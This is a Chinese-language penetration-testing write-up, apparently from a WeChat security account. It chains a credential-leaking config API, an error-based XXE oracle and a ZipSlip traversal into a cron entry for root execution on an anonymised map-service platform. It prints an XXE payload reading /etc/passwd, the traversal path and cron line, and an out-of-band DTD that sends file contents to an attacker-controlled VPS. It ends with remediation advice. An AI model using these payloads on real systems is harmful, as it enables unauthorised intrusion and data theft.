---
title: 【微信】从资产踩点到 root RCE 一次 xx平台的完整打点思路分享
source: https://mp.weixin.qq.com/s/pCwGLTSkdbaHwbJCyK7pHw
source_host: mp.weixin.qq.com
clip_date: 2026-12-01T10:20:05+08:00
trace_id: 6b8a6642-db9e-4103-820d-62b58f4fa774
content_hash: 22ee147dd198a0a02816e9a7cfbc82aa86acb7d50a5b8251cfc10d211d28eced
status: synced
tags:
  - 微信
  - 漏洞分析
  - 协议分析
series: null
feed_source: 公众号聚合·Doonsec
ai_summary: 从未授权配置接口泄露的后台管理凭据入手，再借 XXE 报错差异做不触发文件内容回显的文件探测，最终通过 ZipSlip 写入 cron 并取得 root 执行权。
ai_summary_style: key-points:weak
images_status:
  total: 54
  succeeded: 54
  failed_urls: []
notion_page_id: 42975244-d011-8127-b991-ed2c3a780e4b
ioc: null
---

> 💡 **AI 总结（key-points:weak）**
>
> 从未授权配置接口泄露的后台管理凭据入手，再借 XXE 报错差异做不触发文件内容回显的文件探测，最终通过 ZipSlip 写入 cron 并取得 root 执行权。
> 
> - **资产测绘：** 主站子域爆破，并用备案信息和证书透明度反查；批量检查子域是否在线、识别系统指纹，重点筛出“低出镜率、功能重”的系统，最终锁定一个地图服务平台。
> - **凭据泄露：** `POST /center/store/batch/query` 允许匿名读取，其返回的业务配置里直接内嵌了 `Authorization: Basic` 的管理凭据（map_token），一次匿名请求即越过登录态。
> - **无回显 XXE：** XML 导入接口不返回文件内容，但访问不存在的文件时会明确报 `No such file or directory`，因此可以该报错差异作为判断文件是否存在的依据。
> - **ZipSlip 探测：** 实测 1~7 层 `../` 前缀穿越，5 层命中 `/home/tmp/`，6、7 层命中 `/tmp/`；而 `a/../../../etc/x` 这类 mid-path 穿越在 create 阶段就返回 400。
> - **root 闭环：** 写入 `/etc/cron.d/` 的条目为 `* * * * * root id > /tmp/...`；先用 XXE 确认文件已写入，再通过 VPS 上的 `/dtd` 加参数实体把内容拼成外带 URL，日志收到 `uid=0` 与 `system_cronjob_t`。
> - **修复要点：** 禁用外部实体与远程 DTD、解压前做 canonical path 归一化校验、解压账号降权、接口鉴权与文件类型白名单、WAF 补 multipart 体内检测与出站流量监测。

**三垣网安** *2026年11月29日 00:02*

READING

一、资产测绘：站点是怎么被找到的

![图片](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/11/5e75ef338a643a29.png)

![图片](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/de7926141cacfbb3.png)

打点第一步不是看站，而是画资产面。高校类目标的思路：

1\. 主站 → 子域枚举：从主站域名出发，对子域做爆破 + 备案/证书透明度反查，收出一批业务系统子域

2\. 指纹筛选：子域批量探活 + 指纹识别，重点筛"低出镜率、功能重"的系统——门户、教务这些常年被轮，而 数据可视化、内部业务中台 这类往往防护粗糙

3\. 锁定目标：一个 xx地图服务平台进入视野。这类系统的特点是：后台功能多（上传/解析/渲染），而且地图数据解析历来是重灾区

![图片](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/267c13f65ffb6f12.png)

READING

二、功能踩点：登录态卡住了大多数人

踩点时发现：系统大部分功能都需要登录态，后台接口没凭据就是一堵墙。很多人到这里就直接放弃了——换个站继续。但有些防护薄弱的高价值功能，偏偏就躲在登录后面。

这个阶段没有硬闯，先翻登录前能拿到的信息：

• 先摸未鉴权面：对前端加载的所有 XHR 逐个翻响应体，确认哪些接口匿名可读。这个步骤很枯燥，但不少高危漏洞的线索就是从这里翻出来的。

## 匿名接口泄露管理凭据

• 收获：一个前端配置读取类接口（POST /center/store/batch/query）匿名可读，返回的业务配置里直接塞着后台的管理凭据（放在 Authorization: Basic 请求头里）——后面测到的几个管理接口，都能用这份凭据访问。一次匿名 HTTP 请求 = 管理凭据到手，没有登录、没有爆破。

就是下图这个 map_token，混在一堆业务配置里，不仔细翻还真容易漏掉。

![图片](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/03a3a4bcce4b61d1.png)

READING

三、功能踩点：登录态内的功能面

凭据到手，那堵登录态墙等于不存在了。但进去不是乱逛的，思路还是那几条：

1\. 首先翻有没有上传口子

2\. 再看接口鉴权有没有松的

3\. 参数上顺手摸一摸有没有 SQL 注入的口子

翻了一圈，最后盯上了这两个功能：

• 地图瓦片包上传——可以上传压缩包，服务端会解压

• 演示文件导入——导入的是 XML 文件，服务端会解析

压缩包传上去还要在服务端解压，先想到的就是解压路径有没有限制，会不会有 ZipSlip 路径穿越；XML 导入这边，则留意一下有没有 XXE。

这次先看上传解压这边。对应的接口也翻出来了：

![图片](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/907935cc423d07ca.png)

READING

四、插一句：遇到拦截怎么办

1、接口找到了，接下来就是验证前面的想法。这里先插一句：平时测试如果遇到拦截，先别急着认定是 WAF。

先看正常业务请求能不能通过，再对照具体的返回内容。登录态过期、参数错误、文件大小超限，都可能让请求失败，光看 400、403 分不清楚。

2、怀疑是安全策略拦截，就把请求、响应和时间记下来，能查日志就对照日志，拿不准就跟维护方核实。这块先不往深了说，接着看 XML 导入的响应。

READING

五、文件验证：error-based XXE oracle

## 无回显 XXE 报错探测

这时候就有人问了：光上传？？？又没有回显，你咋知道成功了，万一只是接口报了个成功呢？好问题，所以前面的 XML 导入功能就有用了。有 XML 解析，就看看外部实体到底开没开。那还说啥了，直接开测。

对 XML 导入接口做 XXE 探测，确认外部实体解析生效——上传要真能落盘才算数，不然全是嘴炮。

可是一试发现，该接口不直接回显文件内容，成功响应里的 properties 也是空的，这不就拉闸了？

再对比几次返回，发现还有点区别：访问不存在的文件时，接口会明确报 No such file or directory。内容虽然没拿到，但这个差异能帮着判断文件是否存在。几种返回放在一起看：

![图片](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/7254deefdf6039ed.png)

![图片](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/deb403c852dcede1.png)

上面是几次测试的返回。测试用的 XML 也贴一下，下面这段引用的是 /etc/passwd，对应响应就在代码后面：

<?xml version="1.0"?>  
  
<!DOCTYPE present \[<!ENTITY xxe SYSTEM "file:///etc/passwd">\]>  
  
<present><name>&xxe;</name></present>

![图片](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/20a701f380279117.png)

到这里，拿到的是响应差异，还没拿到文件内容。不过，用来判断候选位置有没有文件，已经能帮上忙了。至于内容能不能拿到，后面接着看

READING

六、RCE 链子：ZipSlip 穿越 → cron root 执行

## ZipSlip 解压落点探测

上传入口找到了，文件在不在也有办法判断了。接下来先看解压出来的文件会落在哪，能不能执行，等确认写进去再说。

**6.1 ZipSlip 落点探测**

这次对 zip 条目里的../ 做了 1~7 层测试，再检查两个候选位置有没有文件，结果如下：

![图片](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/a60c266571dbde25.png)

表里的 200 是成功响应，400 对应明确的 No such file or directory 报错。这里要连着响应内容看，不能把所有 400 都当成文件不存在。

![图片](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/3ed6152c2abf7b9a.png)

这里有几个坑：

1、5 层命中 /home/tmp/，6、7 层命中 /tmp/；1~4 层只是在这两个候选位置没找到文件，还不能直接说是父目录不存在、写入失败

2、mid-path 穿越（a/../../../etc/x）在 create 阶段就被 400，前缀式穿越可行

3、这里先别把“能写”和“服务进程是 root”画等号。接下来验证 /etc/cron.d/ 这个落点，最后再看任务的实际执行身份

**6.2 cron 计划任务写入**

## cron 写入与 root 执行验证

../../../../../../etc/cron.d/pwnw_xxx → \* \* \* \* \* root id > /tmp/pwnw_xxx

![图片](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/315bca4e90a3c701.png)

cron 条目里的 % 有特殊含义，不能直接当普通字符看。这次命令输出重定向到文件，不做复杂嵌套。

**6.3 闭环验证a**

1.  写：zip 上传 + unzip → cron 文件落盘
    

2\. 验：通过 XXE 响应差异检查 /etc/cron.d/pwnw_xxx 是否存在，先确认落盘

3\. 等：等待 crond 调度，再检查结果文件 /tmp/pwnw_xxx

4\. 读：结果文件从不存在变为存在；后续错误响应里出现了 uid=0，带外日志也收到了结果，见下面两张图

![图片](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/1e86bc1e26b1a645.png)

**6.4 OOB 实时带外取证**

在 VPS 起极简 HTTP 服务：/dtd 返回 DTD，其余路径记日志。用参数实体嵌套把本地文件内容拼进外带 URL：

<!ENTITY % file SYSTEM "file:///tmp/pwnw_xxx">  
  
<!ENTITY % eval "<!ENTITY % send SYSTEM 'http://v.v.v.v:18080/leakid?d=%file;'>">  
  
%eval;  
  
%send;

目标侧用一个普通 XXE 包加载远程 DTD 即触发。VPS 日志收到：

/leakid?d=uid=0(root)%20...%20context=system_u:system_r:system_cronjob_t:s0-s0:c0.c1023

结果里能看到 uid=0，SELinux context 也带着 system_cronjob_t，和前面的计划任务执行对上了。

![图片](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/34948210b333f8ea.png)

![图片](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/3ce291689eb057d4.png)

READING

七、全链路复盘

READING

**八、几点经验**

1\. 登录态墙别绕道走：看到"需要登录"先别急着换站，有些高危功能就藏在墙后。先翻前端 XHR 响应体找泄露的凭据，很多"钥匙"就躺在匿名可读的配置接口里

2\. 打点顺序：资产面 → 功能面 → 漏洞验证；遇到拦截先看具体响应，不急着下结论

3\. 别只盯状态码：业务报错和安全拦截都可能表现为请求失败，结合返回内容和日志判断

4\. 报错差异即信道：不回显 ≠ 没线索，这次就是靠具体报错把文件是否落盘对上的

5\. 穿越层数要实测：这次 5 层命中 /home/tmp/，6、7 层命中 /tmp/。层数跟部署目录有关，别记成通用规律

6\. cron 这条路也得看环境：这次最后拿到了 root 执行结果，但“文件能写进去”和“任务已经执行”得分开确认

7\. 写读成对 + OOB 收尾：先确认文件有没有落盘，再核对执行结果。这次错误响应和带外日志里都拿到了内容，前后能对上

READING

## 修复建议

**九、修复建议（同样脱敏**

1、XML 解析器禁用外部实体与远程 DTD（FEATURE_SECURE_PROCESSING 等）

2、zip 解压前对条目名做 canonical path 归一化，校验必须落在目标目录内

3、 解压服务账号降权（非 root），收紧 /etc/cron.d/ 权限

4、create/unzip 接口增加文件类型白名单与会话鉴权

5、WAF 补齐 multipart 文件体内特征检测与出站异常流量监测

READING

十、总结

1、这条链路最值得关注的地方，不是某个单一漏洞，而是多个薄弱点叠加后的放大效应：匿名配置接口泄露凭据、后台接口缺少有效鉴权、XML 解析器允许外部实体、压缩包解压未做路径校验，最终让攻击者能够把文件写入 cron 目录并获得 root 执行权。

2、对测试人员来说，这篇文章最重要的经验是：不要被登录态轻易挡住，也不要只看状态码下结论。报错信息、响应差异、文件落盘情况和带外结果，都可能成为验证漏洞的关键证据。对开发方来说，则应从 XML 安全、压缩包解压鉴权、目录归一化、服务账号降权等方面进行加固。本文仅用于授权环境下的安全测试与技术研究。

搜索三垣网安，学习更多网安技术

期待你的

分享

点赞

在看

#渗透测试 #ZipSlip #XXE #登录态绕过 #RCE

综合渗透｜漏洞组合Getshell&SRC实战 · 目录
